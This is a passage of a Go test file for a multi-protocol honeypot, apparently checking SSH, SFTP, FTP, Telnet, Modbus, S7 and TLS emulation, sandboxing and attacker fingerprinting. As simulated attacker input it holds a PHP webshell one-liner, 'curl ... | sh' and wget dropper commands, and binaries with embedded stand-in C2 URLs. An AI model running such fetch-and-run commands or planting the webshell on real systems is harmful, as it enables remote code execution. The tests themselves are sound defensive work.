	// 1st attempt must be rejected while still emitting ssh.credential + HASSH client_fp.
	if c, err := gossh.Dial("tcp", addr, &gossh.ClientConfig{
		User: "ubuntu", Auth: []gossh.AuthMethod{gossh.Password("FirstTry123!")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), Timeout: 3 * time.Second,
	}); err == nil {
		_ = c.Close()
		t.Fatal("expected 1st attempt to be rejected under auth_policy=reject_first_attempt")
	}
	ev1 := waitType(t, events, "ssh.credential")
	if ev1.Payload["accepted"] != false || ev1.Payload["password"] != "FirstTry123!" {
		t.Fatalf("unexpected 1st attempt event: %#v", ev1.Payload)
	}
	if fp, ok := ev1.Payload["client_fp"].(map[string]any); !ok || fp["kind"] != "hassh" || len(fp["hash"].(string)) != 32 {
		t.Fatalf("ssh.credential missing HASSH client_fp: %#v", ev1.Payload["client_fp"])
	}

	// Lie-detection probe password must still be rejected even on attempt >= 2.
	if c, err := gossh.Dial("tcp", addr, &gossh.ClientConfig{
		User: "ubuntu", Auth: []gossh.AuthMethod{gossh.Password("honeypot_probe_check")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), Timeout: 3 * time.Second,
	}); err == nil {
		_ = c.Close()
		t.Fatal("honeypot_probe_check lie-detection password should have been rejected")
	}
	evProbe := waitType(t, events, "ssh.credential")
	if evProbe.Payload["accepted"] != false {
		t.Fatalf("expected probe accepted=false, got %#v", evProbe.Payload)
	}

	// Real 2nd+ credential succeeds!
	c, err := gossh.Dial("tcp", addr, &gossh.ClientConfig{
		User: "ubuntu", Auth: []gossh.AuthMethod{gossh.Password("RealAdmin#2026")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), Timeout: 3 * time.Second,
	})
	if err != nil {
		t.Fatalf("expected retry attempt to succeed: %v", err)
	}
	_ = c.Close()
	evAccept := waitType(t, events, "ssh.credential")
	if evAccept.Payload["accepted"] != true {
		t.Fatalf("expected accepted=true, got %#v", evAccept.Payload)
	}

	// Also verify PublicKeyCallback emits ssh_key_fp for real Ed25519 keypairs.
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	sshSigner, _ := gossh.NewSignerFromKey(priv)
	sshPub, _ := gossh.NewPublicKey(pub)
	wantFP := gossh.FingerprintSHA256(sshPub)
	_, _ = gossh.Dial("tcp", addr, &gossh.ClientConfig{
		User: "git", Auth: []gossh.AuthMethod{gossh.PublicKeys(sshSigner)},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), Timeout: 3 * time.Second,
	})
	evPub := waitType(t, events, "ssh.credential")
	if evPub.Payload["ssh_key_fp"] != wantFP {
		t.Fatalf("ssh_key_fp = %v, want %s", evPub.Payload["ssh_key_fp"], wantFP)
	}
}

func TestSSHDistroCoherenceInteractivePTYEchoBackspaceAndCoWSandbox(t *testing.T) {
	events := make(chan protocol.Event, 32)
	svc := &SSHService{}
	port := freePort(t)
	tgt := target("ssh", port)
	tgt.Config["ssh_banner"] = "SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u2"
	tgt.Config["hostname"] = "deb-gw-01"
	if err := svc.Start(context.Background(), tgt, func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	client, err := gossh.Dial("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)), &gossh.ClientConfig{
		User: "deploy", Auth: []gossh.AuthMethod{gossh.Password("DeployPass!")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), Timeout: 3 * time.Second,
	})
	if err != nil {
		t.Fatal(err)
	}
	defer client.Close()

	sess, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	defer sess.Close()
	if err := sess.RequestPty("xterm", 24, 80, gossh.TerminalModes{}); err != nil {
		t.Fatal(err)
	}
	stdin, _ := sess.StdinPipe()
	stdout, _ := sess.StdoutPipe()
	if err := sess.Shell(); err != nil {
		t.Fatal(err)
	}

	// Type command with deliberate typo + Backspace (0x7f): "ecoh\x7f\x7fho pty_ok > /tmp/flag.txt && cd /tmp && pwd && ls -la && cat flag.txt /etc/os-release && uname -r\r"
	_, _ = io.WriteString(stdin, "ecoh\x7f\x7fho pty_ok > /tmp/flag.txt && cd /tmp && pwd && ls -la && cat flag.txt /etc/os-release && uname -r\rexit\r")
	rawOut, err := io.ReadAll(stdout)
	if err != nil {
		t.Fatal(err)
	}
	text := string(rawOut)
	for _, want := range []string{
		"deploy@deb-gw-01:~$ ",
		"\b \b",
		"deploy@deb-gw-01:/tmp$ ",
		"/tmp\r\n",
		"flag.txt",
		"pty_ok",
		`NAME="Debian GNU/Linux"`,
		"6.1.0-18-amd64",
	} {
		if !strings.Contains(text, want) {
			t.Fatalf("PTY shell output missing %q in:\n%s", want, text)
		}
	}
	if strings.Contains(text, "Ubuntu") {
		t.Fatalf("Debian ssh_banner pot leaked Ubuntu string in:\n%s", text)
	}

	// Verify CoW persistence across a second exec session from the same source IP, and isolation from another source IP.
	execSess, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	persisted, err := execSess.CombinedOutput("cat /tmp/flag.txt && id && cat /etc/passwd | grep deploy")
	_ = execSess.Close()
	if err != nil || !strings.Contains(string(persisted), "pty_ok") || !strings.Contains(string(persisted), "uid=1000(deploy)") || !strings.Contains(string(persisted), "deploy:x:1000:") {
		t.Fatalf("CoW persistence across exec session failed: %q (%v)", string(persisted), err)
	}

	otherVFS := newVirtualShellSession("deploy", "deb-gw-01", "SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u2", svc.sandbox, protocol.Endpoint{IP: "198.51.100.88"}, protocol.Endpoint{IP: "127.0.0.1", Port: port})
	otherOut, code, _ := otherVFS.ExecuteLine("cat /tmp/flag.txt")
	if code == 0 || strings.Contains(otherOut, "pty_ok") {
		t.Fatalf("attacker VFS state leaked across source IPs: %q", otherOut)
	}
}

func TestSSHInMemorySCPUploadAndSFTPUploadZeroDiskWrites(t *testing.T) {
	events := make(chan protocol.Event, 32)
	svc := &SSHService{}
	port := freePort(t)
	if err := svc.Start(context.Background(), target("ssh", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	client, err := gossh.Dial("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)), &gossh.ClientConfig{
		User: "root", Auth: []gossh.AuthMethod{gossh.Password("toor123")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), Timeout: 3 * time.Second,
	})
	if err != nil {
		t.Fatal(err)
	}
	defer client.Close()

	// 1. SCP upload of an ELF binary containing an embedded C2 URL.
	elfPayload := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, []byte("curl http://198.51.100.200/stage2.bin")...)
	elfHash := sha256.Sum256(elfPayload)
	wantELFSHA := hex.EncodeToString(elfHash[:])
	hostGuardPath := filepath.Join(os.TempDir(), "honeynet_must_never_touch_disk_scp.elf")
	_ = os.Remove(hostGuardPath)

	scpSess, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	scpIn, _ := scpSess.StdinPipe()
	scpOut, _ := scpSess.StdoutPipe()
	if err := scpSess.Start("scp -t " + hostGuardPath); err != nil {
		t.Fatal(err)
	}
	ack := make([]byte, 1)
	if _, err := io.ReadFull(scpOut, ack); err != nil || ack[0] != 0 {
		t.Fatalf("SCP initial ack = %v, %v", ack, err)
	}
	_, _ = fmt.Fprintf(scpIn, "C0755 %d drop.elf\n", len(elfPayload))
	if _, err := io.ReadFull(scpOut, ack); err != nil || ack[0] != 0 {
		t.Fatalf("SCP header ack = %v, %v", ack, err)
	}
	_, _ = scpIn.Write(elfPayload)
	_, _ = scpIn.Write([]byte{0})
	if _, err := io.ReadFull(scpOut, ack); err != nil || ack[0] != 0 {
		t.Fatalf("SCP completion ack = %v, %v", ack, err)
	}
	_ = scpIn.Close()
	_ = scpSess.Wait()

	if _, statErr := os.Stat(hostGuardPath); !os.IsNotExist(statErr) {
		_ = os.Remove(hostGuardPath)
		t.Fatalf("CRITICAL: SCP wrote attacker payload to host disk at %s!", hostGuardPath)
	}

	scpEv := waitType(t, events, "ssh.upload")
	if scpEv.Payload["transfer"] != "scp" || scpEv.Payload["sha256"] != wantELFSHA || scpEv.Payload["magic"] != "ELF" {
		t.Fatalf("unexpected SCP upload event: %#v", scpEv.Payload)
	}
	if len(protocol.ReadArtifacts(scpEv.Payload)) < 2 {
		t.Fatalf("expected file + download_url artifacts on SCP upload: %#v", scpEv.Payload["artifacts"])
	}

	// 2. SFTP v3 upload of a PHP webshell.
	sftpSess, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	if err := sftpSess.RequestSubsystem("sftp"); err != nil {
		t.Fatalf("RequestSubsystem(sftp): %v", err)
	}
	sftpIn, _ := sftpSess.StdinPipe()
	sftpOut, _ := sftpSess.StdoutPipe()

	// SSH_FXP_INIT (version 3)
	_ = writeSFTPPacket(sftpIn, sshFXPInit, []byte{0, 0, 0, 3})
	pktType, _, err := readSFTPPacket(sftpOut)
	if err != nil || pktType != sshFXPVersion {
		t.Fatalf("SFTP version = %d, %v", pktType, err)
	}

	// SSH_FXP_OPEN /tmp/shell.php (WRITE | CREAT | TRUNC)
	var openBody []byte
	openBody = sftpAppendUint32(openBody, 1)
	openBody = sftpAppendString(openBody, "/tmp/shell.php")
	openBody = sftpAppendUint32(openBody, sshFXFWrite|sshFXFCreat|sshFXFTrunc)
	openBody = sftpAppendUint32(openBody, 0) // attrs flags
	_ = writeSFTPPacket(sftpIn, sshFXPOpen, openBody)
	pktType, respBody, err := readSFTPPacket(sftpOut)
	if err != nil || pktType != sshFXPHandle {
		t.Fatalf("SFTP open = %d, %v", pktType, err)
	}
	_, rest, _ := sftpReadUint32(respBody)
	handleID, _, _ := sftpReadString(rest)

	webshell := []byte(`<?php system($_GET["cmd"]); ?>`)
	wsSum := sha256.Sum256(webshell)
	var writeBody []byte
	writeBody = sftpAppendUint32(writeBody, 2)
	writeBody = sftpAppendString(writeBody, handleID)
	writeBody = sftpAppendUint64(writeBody, 0)
	writeBody = sftpAppendUint32(writeBody, uint32(len(webshell)))
	writeBody = append(writeBody, webshell...)
	_ = writeSFTPPacket(sftpIn, sshFXPWrite, writeBody)
	if pktType, _, err = readSFTPPacket(sftpOut); err != nil || pktType != sshFXPStatus {
		t.Fatalf("SFTP write status = %d, %v", pktType, err)
	}

	var closeBody []byte
	closeBody = sftpAppendUint32(closeBody, 3)
	closeBody = sftpAppendString(closeBody, handleID)
	_ = writeSFTPPacket(sftpIn, sshFXPClose, closeBody)
	_, _, _ = readSFTPPacket(sftpOut)
	_ = sftpIn.Close()
	_ = sftpSess.Close()

	sftpEv := waitType(t, events, "ssh.upload")
	if sftpEv.Payload["transfer"] != "sftp" || sftpEv.Payload["sha256"] != hex.EncodeToString(wsSum[:]) || sftpEv.Payload["magic"] != "Webshell/Script" {
		t.Fatalf("unexpected SFTP upload event: %#v", sftpEv.Payload)
	}

	// Confirm uploaded SFTP file is readable inside the attacker's CoW VFS via SSH exec!
	verifySess, _ := client.NewSession()
	vfsCat, _ := verifySess.CombinedOutput("cat /tmp/shell.php")
	_ = verifySess.Close()
	if !strings.Contains(string(vfsCat), "system($_GET") {
		t.Fatalf("SFTP upload was not visible in CoW VFS: %q", string(vfsCat))
	}
}

func TestAITerminalArtifactCaptureAndOptInCommandForensics(t *testing.T) {
	setDecoyModel(t, "", "", "")

	// 1. Default privacy mode: arbitrary non-IOC text is NOT persisted, but high-confidence second-stage IOCs ARE captured in artifacts.
	fDefault := openTerminal(t, "telnet", true)
	r, w := fDefault.console(t)
	terminalWrite(t, w, "wget http://198.51.100.77/dropper.sh\r\n")
	_ = terminalPrompt(t, r, "/")
	ev := <-fDefault.events
	if _, hasCmd := ev.Payload["command"]; hasCmd {
		t.Fatalf("default ai_terminal mode leaked raw command field: %#v", ev.Payload)
	}
	arts := protocol.ReadArtifacts(ev.Payload)
	if len(arts) == 0 || arts[0].Kind != protocol.ArtifactKindURL {
		t.Fatalf("expected second-stage URL artifact in ai_terminal event, got %#v", ev.Payload)
	}

	// 2. Opt-in ai_terminal_record_commands: true records bounded/sanitized command + artifacts.
	svc, _ := New("telnet")
	p := target("telnet", 0)
	p.Config["ai_terminal"] = true
	p.Config["ai_terminal_record_commands"] = true
	events := make(chan protocol.Event, 8)
	if _, err := StartMonitored(t.Context(), svc, p, func(e protocol.Event) { events <- e }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()
	conn, err := net.DialTimeout("tcp", svc.(*TelnetService).listener.Addr().String(), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(3 * time.Second))
	tr := bufio.NewReader(conn)
	_ = terminalPrompt(t, tr, "/")
	terminalWrite(t, conn, "curl -fsSL http://198.51.100.88/ldr.sh | sh\r\n")
	_ = terminalPrompt(t, tr, "/")
	optEv := <-events
	if optEv.Payload["command"] != "curl -fsSL http://198.51.100.88/ldr.sh | sh" || len(protocol.ReadArtifacts(optEv.Payload)) == 0 {
		t.Fatalf("opt-in ai_terminal_record_commands failed: %#v", optEv.Payload)
	}
}

// --- Task 4: FTP PASV/STOR CoW, Modbus 0x2B + CoW, S7 0x07 SZL + CoW ---

var pasvTupleRe = regexp.MustCompile(`\((\d+),(\d+),(\d+),(\d+),(\d+),(\d+)\)`)
var epsvPortRe = regexp.MustCompile(`\(\|\|\|(\d+)\|\)`)

func TestFTPCoWDirectoryPASVEPSVAndInMemorySTORCapture(t *testing.T) {
	events := make(chan protocol.Event, 32)
	svc := &FTPService{}
	port := freePort(t)
	if err := svc.Start(context.Background(), target("ftp", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	ctrl := dialTCP(t, port)
	defer ctrl.Close()
	r := bufio.NewReader(ctrl)
	_, _ = r.ReadString('\n') // 220

	cmd := func(line string) string {
		t.Helper()
		_, _ = io.WriteString(ctrl, line+"\r\n")
		resp, err := r.ReadString('\n')
		if err != nil {
			t.Fatalf("%s read err: %v", line, err)
		}
		return resp
	}
	_ = cmd("USER deploy")
	_ = cmd("PASS secret123")

	// PASV + LIST baseline
	pasvLine := cmd("PASV")
	m := pasvTupleRe.FindStringSubmatch(pasvLine)
	if len(m) != 7 {
		t.Fatalf("PASV response = %q", pasvLine)
	}
	p1, _ := strconv.Atoi(m[5])
	p2, _ := strconv.Atoi(m[6])
	dataConn1 := dialTCP(t, p1*256+p2)
	if resp := cmd("LIST"); !strings.HasPrefix(resp, "150 ") {
		t.Fatalf("LIST 150 = %q", resp)
	}
	listing1, _ := io.ReadAll(dataConn1)
	_ = dataConn1.Close()
	_, _ = r.ReadString('\n') // 226
	if !strings.Contains(string(listing1), "README.txt") {
		t.Fatalf("baseline FTP LIST = %q", string(listing1))
	}

	// EPSV + STOR PE binary in memory
	epsvLine := cmd("EPSV")
	em := epsvPortRe.FindStringSubmatch(epsvLine)
	if len(em) != 2 {
		t.Fatalf("EPSV response = %q", epsvLine)
	}
	epsvPort, _ := strconv.Atoi(em[1])
	dataConn2 := dialTCP(t, epsvPort)
	if resp := cmd("STOR agent.exe"); !strings.HasPrefix(resp, "150 ") {
		t.Fatalf("STOR 150 = %q", resp)
	}
	pePayload := append([]byte{'M', 'Z', 0x90, 0x00}, []byte("http://198.51.100.55/c2")...)
	peSum := sha256.Sum256(pePayload)
	_, _ = dataConn2.Write(pePayload)
	_ = dataConn2.Close()
	if doneLine, _ := r.ReadString('\n'); !strings.HasPrefix(doneLine, "226 ") {
		t.Fatalf("STOR completion = %q", doneLine)
	}

	upEv := waitType(t, events, "ftp.upload")
	if upEv.Payload["sha256"] != hex.EncodeToString(peSum[:]) || upEv.Payload["magic"] != "PE/MZ" || len(protocol.ReadArtifacts(upEv.Payload)) < 2 {
		t.Fatalf("unexpected ftp.upload event: %#v", upEv.Payload)
	}

	// SIZE confirms uploaded file exists in CoW VFS!
	if sizeResp := cmd("SIZE agent.exe"); strings.TrimSpace(sizeResp) != fmt.Sprintf("213 %d", len(pePayload)) {
		t.Fatalf("SIZE agent.exe = %q", sizeResp)
	}
}

func TestModbusReadDeviceID0x2BAndCoWRegisterCoilState(t *testing.T) {
	events := make(chan protocol.Event, 32)
	svc := &ModbusService{}
	port := freePort(t)
	if err := svc.Start(context.Background(), target("modbus", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	conn := dialTCP(t, port)
	defer conn.Close()

	roundtrip := func(txID uint16, pdu []byte) []byte {
		t.Helper()
		if err := writeModbusFrame(conn, txID, 1, pdu); err != nil {
			t.Fatal(err)
		}
		_, _, respPDU, err := readModbusFrame(conn)
		if err != nil {
			t.Fatal(err)
		}
		return respPDU
	}

	// 1. Function 0x2B / MEI 0x0E Read Device Identification (Basic = 0x01)
	devResp := roundtrip(1, []byte{0x2b, 0x0e, 0x01, 0x00})
	if len(devResp) < 10 || devResp[0] != 0x2b || devResp[1] != 0x0e || devResp[6] != 3 {
		t.Fatalf("Modbus 0x2B/0x0E response = %x", devResp)
	}
	matched := false
	for _, cand := range modbusIdentityPool {
		if bytes.Contains(devResp, []byte(cand.VendorName)) && bytes.Contains(devResp, []byte(cand.ProductCode)) && bytes.Contains(devResp, []byte(cand.MajorMinorRevision)) {
			matched = true
			break
		}
	}
	if !matched {
		t.Fatalf("Modbus 0x2B missing valid PLC device identification strings: %q", string(devResp))
	}
	waitType(t, events, "modbus.device_id")

	// 2. Write Multiple Registers (FC 16) at address 10 -> Read Holding Registers (FC 03)
	writeRegs := roundtrip(2, []byte{16, 0, 10, 0, 2, 4, 0x12, 0x34, 0xab, 0xcd})
	if !bytes.Equal(writeRegs, []byte{16, 0, 10, 0, 2}) {
		t.Fatalf("FC 16 response = %x", writeRegs)
	}
	readRegs := roundtrip(3, []byte{3, 0, 10, 0, 2})
	if !bytes.Equal(readRegs, []byte{3, 4, 0x12, 0x34, 0xab, 0xcd}) {
		t.Fatalf("FC 03 CoW read-after-write = %x, want 03041234abcd", readRegs)
	}

	// 3. Write Single Coil (FC 05) at address 3 -> Read Coils (FC 01)
	_ = roundtrip(4, []byte{5, 0, 3, 0xff, 0x00})
	readCoils := roundtrip(5, []byte{1, 0, 0, 0, 8})
	if !bytes.Equal(readCoils, []byte{1, 1, 1 << 3}) {
		t.Fatalf("FC 01 CoW coil read-after-write = %x", readCoils)
	}

	// Verify another attacker IP reads clean zero baseline.
	otherRead := svc.respondPDU("198.51.100.99", []byte{3, 0, 10, 0, 2})
	if !bytes.Equal(otherRead, []byte{3, 4, 0, 0, 0, 0}) {
		t.Fatalf("Modbus register write leaked to another source IP: %x", otherRead)
	}
}

func TestS7UserdataSZL0x0011And0x001cAndCoWDataBlockReadAfterWrite(t *testing.T) {
	events := make(chan protocol.Event, 32)
	svc := &S7Service{}
	port := freePort(t)
	if err := svc.Start(context.Background(), target("s7comm", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	conn := dialTCP(t, port)
	defer conn.Close()

	// COTP Connection + S7 Setup Communication
	_ = writeS7TPKT(conn, []byte{0x11, 0xe0, 0, 0, 0, 1, 0, 0xc0, 1, 0x0a, 0xc1, 2, 0x01, 0x00, 0xc2, 2, 0x01, 0x02})
	_, _ = readS7TPKT(conn)
	_ = writeS7Job(conn, 1, []byte{0xf0, 0, 0, 1, 0, 1, 0x01, 0xe0}, nil)
	_, _ = readS7TPKT(conn)

	sendSZL := func(ref uint16, szlID, szlIndex uint16) []byte {
		t.Helper()
		params := []byte{0x00, 0x01, 0x12, 0x04, 0x11, 0x44, 0x01, 0x00}
		data := []byte{0xff, 0x09, 0x00, 0x04, byte(szlID >> 8), byte(szlID), byte(szlIndex >> 8), byte(szlIndex)}
		hdr := make([]byte, 10)
		hdr[0], hdr[1] = 0x32, 0x07 // ROSCTR = USERDATA
		binary.BigEndian.PutUint16(hdr[4:6], ref)
		binary.BigEndian.PutUint16(hdr[6:8], uint16(len(params)))
		binary.BigEndian.PutUint16(hdr[8:10], uint16(len(data)))
		pkt := append([]byte{0x02, 0xf0, 0x80}, hdr...)
		pkt = append(pkt, params...)
		pkt = append(pkt, data...)
		if err := writeS7TPKT(conn, pkt); err != nil {
			t.Fatal(err)
		}
		resp, err := readS7TPKT(conn)
		if err != nil {
			t.Fatal(err)
		}
		return resp
	}

	// 1. SZL 0x0011 Module Identification
	szl11 := sendSZL(10, 0x0011, 0x0001)
	if szl11[4] != 0x07 {
		t.Fatalf("SZL 0x0011 unexpected ROSCTR: %x", szl11)
	}
	matchedS7 := false
	for _, cand := range s7IdentityPool {
		if bytes.Contains(szl11, []byte(cand.order)) {
			matchedS7 = true
			break
		}
	}
	if !matchedS7 {
		t.Fatalf("SZL 0x0011 missing valid Siemens Order Number: %x", szl11)
	}
	waitType(t, events, "s7.szl")

	// 2. SZL 0x001c Component Identification
	szl1c := sendSZL(11, 0x001c, 0x0000)
	matchedComp := false
	for _, cand := range s7IdentityPool {
		if bytes.Contains(szl1c, []byte(cand.system)) && bytes.Contains(szl1c, []byte(cand.module)) {
			matchedComp = true
			break
		}
	}
	if !matchedComp {
		t.Fatalf("SZL 0x001c missing valid PLC component strings: %x", szl1c)
	}

	// 3. Write 4 bytes (0xde, 0xad, 0xbe, 0xef) to DB1.DBB0..3 and read back!
	writeParams := []byte{0x05, 0x01, 0x12, 0x0a, 0x10, 0x02, 0x00, 0x04, 0x00, 0x01, 0x84, 0x00, 0x00, 0x00}
	writeData := []byte{0x00, 0x04, 0x00, 0x20, 0xde, 0xad, 0xbe, 0xef}
	if err := writeS7Job(conn, 12, writeParams, writeData); err != nil {
		t.Fatal(err)
	}
	writeAck, err := readS7TPKT(conn)
	if err != nil || writeAck[len(writeAck)-1] != 0xff {
		t.Fatalf("S7 Write Var ack = %x, %v", writeAck, err)
	}

	readParams := []byte{0x04, 0x01, 0x12, 0x0a, 0x10, 0x02, 0x00, 0x04, 0x00, 0x01, 0x84, 0x00, 0x00, 0x00}
	if err := writeS7Job(conn, 13, readParams, nil); err != nil {
		t.Fatal(err)
	}
	readAck, err := readS7TPKT(conn)
	if err != nil || !bytes.HasSuffix(readAck, []byte{0xde, 0xad, 0xbe, 0xef}) {
		t.Fatalf("S7 CoW Read Var = %x, expected suffix deadbeef", readAck)
	}

	// Confirm another source IP does not see 0xdeadbeef.
	_, isoData := svc.readResponse("198.51.100.77", []s7Item{{TransportSize: 0x02, Length: 4, DBNumber: 1, Area: "data_blocks", Address: 0}})
	if bytes.Contains(isoData, []byte{0xde, 0xad, 0xbe, 0xef}) {
		t.Fatalf("S7 DB write leaked across source IPs: %x", isoData)
	}
}

// --- Task 5: TLS SAN Hardening & JA3 / HASSH Spec Vectors ---

func TestTLSCertSANHardeningNoLoopbackLeakOnRemoteOrUnspecifiedBind(t *testing.T) {
	containsIP := func(list []net.IP, target string) bool {
		want := net.ParseIP(target)
		for _, ip := range list {
			if ip.Equal(want) {
				return true
			}
		}
		return false
	}

	// 1. Unspecified bind ("0.0.0.0" or unset) -> ONLY DNSNames=[DefaultCertCN], ZERO IPAddresses (no 127.0.0.1 / ::1)!
	for _, bindVal := range []string{"", "0.0.0.0", "::"} {
		cfg, err := BuildTLSProfileConfig(map[string]any{"tls_profile": TLSProfileNginxModern, "bind": bindVal}, nil)
		if err != nil {
			t.Fatal(err)
		}
		leaf := cfg.Certificates[0].Leaf
		if len(leaf.IPAddresses) != 0 {
			t.Fatalf("bind=%q leaked IP SANs: %v", bindVal, leaf.IPAddresses)
		}
		if len(leaf.DNSNames) != 1 || leaf.DNSNames[0] != leaf.Subject.CommonName || leaf.DNSNames[0] == "web-edge-01.internal" {
			t.Fatalf("bind=%q unexpected DNS SANs: %v (CN=%q)", bindVal, leaf.DNSNames, leaf.Subject.CommonName)
		}
	}

	// 2. Specific remote Dark-IP bind ("192.0.2.40") -> IPAddresses=[192.0.2.40], ZERO 127.0.0.1 / ::1 / localhost!
	cfgRemote, err := BuildTLSProfileConfig(map[string]any{"tls_profile": TLSProfileIISWindows, "bind": "192.0.2.40"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	leafRemote := cfgRemote.Certificates[0].Leaf
	if len(leafRemote.IPAddresses) != 1 || !containsIP(leafRemote.IPAddresses, "192.0.2.40") || containsIP(leafRemote.IPAddresses, "127.0.0.1") {
		t.Fatalf("bind=192.0.2.40 unexpected IP SANs: %v", leafRemote.IPAddresses)
	}
	for _, dns := range leafRemote.DNSNames {
		if strings.EqualFold(dns, "localhost") {
			t.Fatalf("bind=192.0.2.40 leaked localhost DNS SAN: %v", leafRemote.DNSNames)
		}
	}

	// 3. Explicit loopback bind ("127.0.0.1") -> includes 127.0.0.1, ::1, and localhost.
	cfgLoop, err := BuildTLSProfileConfig(map[string]any{"tls_profile": TLSProfileNginxModern, "bind": "127.0.0.1"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	leafLoop := cfgLoop.Certificates[0].Leaf
	if !containsIP(leafLoop.IPAddresses, "127.0.0.1") || !containsIP(leafLoop.IPAddresses, "::1") {
		t.Fatalf("bind=127.0.0.1 missing loopback IP SANs: %v", leafLoop.IPAddresses)
	}
}

func TestJA3AndHASSHClientFingerprintingSpecVectorsAndLiveAttach(t *testing.T) {
	// 1. Canonical JA3 vector with RFC 8701 GREASE values (0x0a0a, 0x2a2a, 0x4a4a) filtered out.
	var chBody []byte
	chBody = append(chBody, 0x03, 0x03)              // TLS 1.2 (771)
	chBody = append(chBody, make([]byte, 32)...)     // Random
	chBody = append(chBody, 0x00)                    // SessionID len = 0
	chBody = append(chBody, 0x00, 0x06)              // CipherSuites len = 6
	chBody = append(chBody, 0x0a, 0x0a)              // GREASE -> must be ignored
	chBody = append(chBody, 0x13, 0x01)              // 4865
	chBody = append(chBody, 0xc0, 0x2f)              // 49199
	chBody = append(chBody, 0x01, 0x00)              // Compression methods: [0]

	var exts []byte
	// GREASE extension 0x2a2a -> ignored
	exts = append(exts, 0x2a, 0x2a, 0x00, 0x00)
	// server_name (0)
	exts = append(exts, 0x00, 0x00, 0x00, 0x00)
	// supported_groups (10): GREASE 0x4a4a + X25519 (29) + P-256 (23)
	exts = append(exts, 0x00, 0x0a, 0x00, 0x08, 0x00, 0x06, 0x4a, 0x4a, 0x00, 0x1d, 0x00, 0x17)
	// ec_point_formats (11): uncompressed (0)
	exts = append(exts, 0x00, 0x0b, 0x00, 0x02, 0x01, 0x00)

	chBody = append(chBody, byte(len(exts)>>8), byte(len(exts)))
	chBody = append(chBody, exts...)

	ja3 := ComputeJA3FromClientHelloBody(chBody)
	wantJA3Raw := "771,4865-49199,0-10-11,29-23,0"
	wantJA3Sum := md5.Sum([]byte(wantJA3Raw)) // #nosec G401
	if ja3 == nil || ja3.Raw != wantJA3Raw || ja3.Hash != hex.EncodeToString(wantJA3Sum[:]) {
		t.Fatalf("JA3 vector mismatch: got %+v, want raw=%q", ja3, wantJA3Raw)
	}

	// 2. Canonical Salesforce HASSH vector from SSH_MSG_KEXINIT payload.
	var kex []byte
	kex = append(kex, 20)                  // SSH_MSG_KEXINIT
	kex = append(kex, make([]byte, 16)...) // Cookie
	lists := [10]string{
		"curve25519-sha256,ecdh-sha2-nistp256", // 0: kex
		"ssh-ed25519,rsa-sha2-256",             // 1: host_key (excluded from HASSH)
		"chacha20-poly1305@openssh.com,aes128-gcm@openssh.com", // 2: enc_c2s
		"aes256-ctr",        // 3: enc_s2c (excluded)
		"hmac-sha2-256-etm@openssh.com", // 4: mac_c2s
		"hmac-sha1",         // 5: mac_s2c (excluded)
		"none,zlib@openssh.com", // 6: comp_c2s
		"none",              // 7: comp_s2c (excluded)
		"",                  // 8: lang_c2s
		"",                  // 9: lang_s2c
	}
	for _, item := range lists {
		kex = sftpAppendString(kex, item)
	}
	kex = append(kex, 0, 0, 0, 0, 0) // first_kex_packet_follows + reserved
	hassh := ComputeHASSHFromKexInitPayload(kex)
	wantHASSHRaw := "curve25519-sha256,ecdh-sha2-nistp256;chacha20-poly1305@openssh.com,aes128-gcm@openssh.com;hmac-sha2-256-etm@openssh.com;none,zlib@openssh.com"
	wantHASSHSum := md5.Sum([]byte(wantHASSHRaw)) // #nosec G401
	if hassh == nil || hassh.Raw != wantHASSHRaw || hassh.Hash != hex.EncodeToString(wantHASSHSum[:]) {
		t.Fatalf("HASSH vector mismatch: got %+v, want raw=%q", hassh, wantHASSHRaw)
	}

	// Verify RFC 4253 short SSH_MSG_IGNORE (pktLen=12 < 22) preceding SSH_MSG_KEXINIT is skipped cleanly.
	buildSSHPkt := func(payload []byte) []byte {
		padLen := 8 - ((5 + len(payload)) % 8)
		if padLen < 4 {
			padLen += 8
		}
		pktLen := 1 + len(payload) + padLen
		frame := make([]byte, 4+pktLen)
		frame[0] = byte(pktLen >> 24)
		frame[1] = byte(pktLen >> 16)
		frame[2] = byte(pktLen >> 8)
		frame[3] = byte(pktLen)
		frame[4] = byte(padLen)
		copy(frame[5:], payload)
		return frame
	}
	var sshStream []byte
	sshStream = append(sshStream, []byte("SSH-2.0-OpenSSH_9.6\r\n")...)
	sshStream = append(sshStream, buildSSHPkt([]byte{2, 0, 0, 0, 0})...) // 12-byte SSH_MSG_IGNORE
	sshStream = append(sshStream, buildSSHPkt(kex)...)
	parsedAfterIgnore, complete := tryParseSSHClientKexInitHASSH(sshStream)
	if !complete || parsedAfterIgnore == nil || parsedAfterIgnore.Hash != hassh.Hash {
		t.Fatalf("HASSH failed after short SSH_MSG_IGNORE: complete=%v got=%+v want=%s", complete, parsedAfterIgnore, hassh.Hash)
	}

	// 3. Live TLS IMAPS and LDAPS events carry JA3 client_fp.
	imapsEvents := make(chan protocol.Event, 8)
	_, imapsPort := startTLSService(t, "imaps", imapsEvents)
